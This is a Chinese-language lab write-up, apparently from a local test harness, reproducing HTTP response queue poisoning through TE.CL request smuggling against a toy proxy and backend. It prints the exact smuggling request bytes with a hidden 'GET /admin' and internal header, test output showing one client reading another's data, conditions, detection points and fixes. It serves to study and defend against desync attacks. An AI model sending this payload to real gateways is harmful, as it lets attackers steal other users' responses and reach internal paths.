# 响应队列投毒本地靶场（2026-12-10）

> 结论：**response queue poisoning 已在本地复现**。
> `projects/web/lab08-tecl/queue_poison.py` 的 control / exploit / fixed
> 三条断言全绿；并入 `run-variants.mjs` 后总计 **16 条断言全绿**
> （原 13 条未回退）。只跑 127.0.0.1 临时端口，不联网，纯标准库。
> 靶场是「连接复用 + 响应按序错配」的模型，不是对任何具体产品的测试；
> 边界见第 6、8 节。

## 1. 复现的是什么

前面的 TE.CL / CL.TE / H2.CL / H2.TE 复现的是「多出一条请求」。本靶场补的是
**这条请求如何变成数据泄露**：前端的响应队列按「一请求一响应、先进先出」工作，
后端却因为框架歧义多产生了一条响应。队列从此错位一位：

- 受害者 B 的请求被前端转发后，前端从后端取到的下一条响应是 A 走私出来的
  `GET /admin` 响应（flag），于是 **B 收到 A 的响应**；
- A 再发一条 `/me`，取到的是 **B 的真实响应**（`user=B`），A 因此读到 B 的数据。

一句话：不是「请求走私到后端」，而是「后端的响应被投给了错误的客户端」。

## 2. 模型：前端复用一个后端连接，按序配响应

```text
客户端 A ─┐
          ├─ 前端（一条上游连接，FIFO，一请求一响应）─ 后端（单 TCP 连接，按序回包）
客户端 B ─┘
```

- **后端**：每个 TCP 连接顺序解析请求、按序回包；解析时 **CL 优先**
  （`Content-Length` 存在就只读这么多字节，完全忽略 `Transfer-Encoding`），
  这正是被利用的易受攻击配置。连接保持 keep-alive。
- **前端**：多个客户端连接共用**一条**到后端的 TCP 连接；按请求到达顺序
  逐个转发，每转发一条就读**一条**响应、回给对应客户端。它不校验响应内容
  是否匹配请求——这是响应队列投毒的关键前提。
- 攻击：A#1 同时带 `Content-Length: 10` 和 `Transfer-Encoding: chunked`。
  前端按 TE 收完整 chunked 体（48 字节块数据 + 终止块）整段转发；后端按 CL
  只吃 10 字节（chunk 头），余下 48 字节被当成**同连接下一条请求**。

## 3. 报文与字节

### 3.1 A#1（前端收到的原始请求）

```http
POST / HTTP/1.1
Host: victim
Content-Length: 10
Transfer-Encoding: chunked

30;pad=x\r\n
GET /admin HTTP/1.1\r\nX-Internal: 1\r\nX-P: 123\r\n\r\n
\r\n0\r\n\r\n
```

- `30;pad=x\r\n` = 10 字节（`0x30`=48 字节块数据，带 chunk 扩展）。
- 块数据 `GET /admin HTTP/1.1\r\nX-Internal: 1\r\nX-P: 123\r\n\r\n` = 48 字节。
- 终止块 `0\r\n\r\n` = 5 字节；末尾的 `\r\n` 是块数据后的 CRLF。

### 3.2 后端看到的字节（CL=10）

```text
POST / HTTP/1.1\r\nHost: victim\r\nContent-Length: 10\r\n
Transfer-Encoding: chunked\r\n\r\n
30;pad=x\r\n                  ← 后端只吃这 10 字节作为 A#1 的 body
GET /admin HTTP/1.1\r\nX-Internal: 1\r\nX-P: 123\r\n\r\n   ← 被当成下一条请求
\r\n0\r\n\r\n                  ← chunked 残留，靶场后端容错跳过
```

后端实际处理顺序：

| 序 | 后端解析到的请求 | 响应 |
|---|---|---|
| R1 | `POST /`（CL=10） | `200 OK` `queued-ok` |
| R2 | `GET /admin` + `X-Internal: 1`（走私尾巴） | `200 OK` `FLAG{queue_poisoned}` |
| R3 | `GET /me` + `X-User: B`（B 的真实请求） | `200 OK` `user=B` |
| R4 | `GET /me` + `X-User: A`（A#2） | `200 OK` `user=A` |

### 3.3 前端配响应的顺序

前端只按「转发一条、读一条」工作，不知道 R2 是 A#1 的尾巴产生的：

| 前端转发的请求 | 前端读到的响应 | 回给谁 |
|---|---|---|
| A#1 | R1 `queued-ok` | A（正确） |
| B | **R2 `FLAG{queue_poisoned}`** | **B（错位）** |
| A#2 | **R3 `user=B`** | **A（错位，读到 B 的数据）** |

R4 `user=A` 留在后端连接里，直到下一个请求来取——错位会一直传递下去。

## 4. 错位证据（实测输出）

```text
[exploit] A#1 -> HTTP/1.1 200 OK :: queued-ok
[exploit] B   -> HTTP/1.1 200 OK :: FLAG{queue_poisoned}
[exploit] A#2 -> HTTP/1.1 200 OK :: user=B
PASS v5-exploit: B 收到 A 的走私响应，A#2 收到 B 的真实响应
```

三个关键点：

1. **B 的请求是 `GET /me`（`X-User: B`），收到的却是 flag**，不是 `user=B`；
2. **A#2 的请求是 `GET /me`（`X-User: A`），收到的却是 `user=B`**——A 读到了
   B 的数据；
3. control（正常请求、同一前端）里 A#1/B/A#2 分别拿到
   `queued-ok` / `user=B` / `user=A`，说明错位不是测试脚本本身的问题。

## 5. 复现命令

```powershell
cd C:\Users\25329\Documents\deepseek-harness\default-workspace

# 单跑响应队列投毒靶场（3 条断言，含 A/B 响应行）
python projects\web\lab08-tecl\queue_poison.py

# 只跑某一分支（1 条断言）
python projects\web\lab08-tecl\queue_poison.py --control
python projects\web\lab08-tecl\queue_poison.py --exploit
python projects\web\lab08-tecl\queue_poison.py --fixed

# 五条变体全跑（16 条断言）
node projects\web\lab08-tecl\run-variants.mjs
```

环境：Windows，系统 Python 3.14.10，纯标准库（无第三方依赖，本任务未装包、
未建 `tmp/venv-queue`）。预期尾部：

```text
PASS v5-control: 共享连接 + 正常请求，A/B 各拿各的响应
PASS v5-exploit: B 收到 A 的走私响应，A#2 收到 B 的真实响应
PASS v5-fixed: 每请求独立上游连接，B/A#2 各拿各的响应
WEB_TE_VARIANTS: PASS (16 断言，全绿)
```

## 6. 真实世界条件

本靶场要成立，真实链路需要同时满足：

1. **前端复用后端连接**（连接池 / keep-alive）。若前端每个请求新建一条上游
   连接、读完即关，走私尾巴随连接丢弃，队列不会跨到别的客户端。
2. **前后端框架解析不一致**（这里是前端 TE、后端 CL）。连接复用只是放大
   影响，根因仍是解析差异。
3. **后端连接在解析到异常框架后仍然存活**，且前端只按顺序读响应、不校验
   「响应内容 vs 请求内容」、不主动排空多余字节。
4. **响应队列按序匹配**。HTTP/1.1 在一条连接上天然如此；这正是响应队列投毒
   主要出现在 H1.1 边界的原因。

### keep-alive 与 HTTP/2 多路复用的差异

- **HTTP/1.1 keep-alive**：一条连接上请求/响应严格排队，前端把第 N 条响应
  配给第 N 条请求。多一条响应 = 全体后移一位，是投毒的温床。
- **HTTP/2 多路复用**：每条 stream 有独立 stream id 和 END_STREAM，响应按
  stream 归属，不存在 H1.1 那种「连接级 FIFO 队列」。因此**纯 H2 端到端**
  不会出现本靶场这种按序错配。
- 但风险没有消失：
  - H2 前端降级到 H1.1 上游、并复用 H1.1 连接池时，H1.1 段的队列语义又回来了，
    H2.CL / H2.TE 产生的走私请求可以落到池里影响**下一个用户**；
  - H2 前端把多个 stream 串行化到同一条 H1.1 上游连接时，也存在类似的
    响应归属问题；
  - 浏览器侧 desync（client-side desync）利用的是浏览器自己的连接复用，
    与本靶场的前端模型同源。
- 所以本靶场证明的是**机制层**：H1.1 连接复用 + 框架歧义 + 按序配响应。
  H2 只是换入口，不能据此推断某个 H2 网关必然可打。

### 缓存维度

若前端/中间层有共享缓存，错位响应还可能被写进**受害者请求的缓存键**：
B 请求 `GET /me`，缓存里却存下 A 的 `/admin` 响应（或反之）。这会把一次
错位放大成对所有后续用户的持续投毒。本靶场未建模缓存层，只证明响应错配。

## 7. 检测要点

**响应/请求不匹配（最直接）**

1. 同一客户端收到的响应体与请求不匹配：`X-User`/session/URL 与响应内容里的
   用户标识或页面路径不一致；本靶场就是 `X-User: A` 收到 `user=B`。
2. 响应长度/摘要异常：某条响应比同路径的基线明显变长/变短，或响应体里出现
   不属于该 URL 的字段（如 `/me` 返回 flag、`/static/a.js` 返回 HTML）。
3. 客户端收到「自己没发过的请求」的响应（一条连接上响应数 > 请求数）。

**连接/队列层**

4. 按上游连接统计「转发请求数 vs 收到响应数」；同一连接出现**多余响应**即
   队列错位信号（正常 H1.1 应严格 1:1）。
5. 上游访问日志里同一连接短时间出现非预期流水线，例如「POST / + GET /admin」
   或「/me 之后紧跟 /admin」，尤其带内部头/管理路径。
6. 前端返回 400/连接重置的突发：CL+TE 并存、重复 framing 头被拒是正常防御，
   也可能是攻击者在探测。

**缓存**

7. 缓存键与响应体不一致：缓存条目属于 URL X，响应体却引用 URL Y 或另一个
   用户的数据；对 `/me`、登录后页面等私有路径出现共享缓存命中要重点查。

**工具与差分**

8. 用能发原始字节的客户端（Burp Repeater、自写 socket）在**同一条连接**上
   发 A#1 → B → A#2，比较三条响应；不要用会自动重算 CL、自动重连的库。
9. 对同一请求带/不带 `Transfer-Encoding: chunked` 各发一次，比较响应条数；
   带 TE 时多出响应或后续请求拿到 flag，说明两侧框架不一致。
10. 复测修复：把前端改成每请求独立连接（或严格按 CL 读完再复用、拒绝 CL+TE），
    同一组字节不应再出现错位。

## 8. 模型假设与边界

1. **后端是玩具解析器**：CL 优先、忽略 TE，且对 chunked 终止块残留
   （`\r\n0\r\n\r\n`）做了容错跳过。真实后端可能直接 400/关连接，那样队列
   投毒的条件（连接存活）就不成立；本靶场刻意建模「能存活」的一类。
2. **前端是简化代理**：单 worker、全局 FIFO、一条上游连接、不重试、不缓存、
   不做响应校验。真实网关有连接池、并发、超时、重试，时序更复杂。
3. **只建模顺序执行**：固定 A#1 → B → A#2，未覆盖并发/竞态；真实攻击常靠
   抢时序（在受害者请求到达前植入走私响应）。
4. **fixed 只演示一种修法**：每请求独立上游连接。另一种有效修法是前端拒绝
   CL+TE 并存（400），或严格按 CL 读完并校验响应；禁连接复用只是缓解，
   不是根治。
5. **未建模缓存层**：第 6 节提到的缓存投毒是推论，本靶场没有共享缓存，
   不对缓存行为下结论。
6. **未打真实产品**：结论只到「机制在本地模型里成立」。某个具体
   nginx/Envoy/HAProxy/云 LB 是否可打，要在授权环境逐版本差分测试。
7. **H2 多路复用未建模**：本靶场是 H1.1 模型；H2 端到端的响应归属不同，
   H2 相关的投毒路径应另建模型（降级 + H1.1 连接池）。
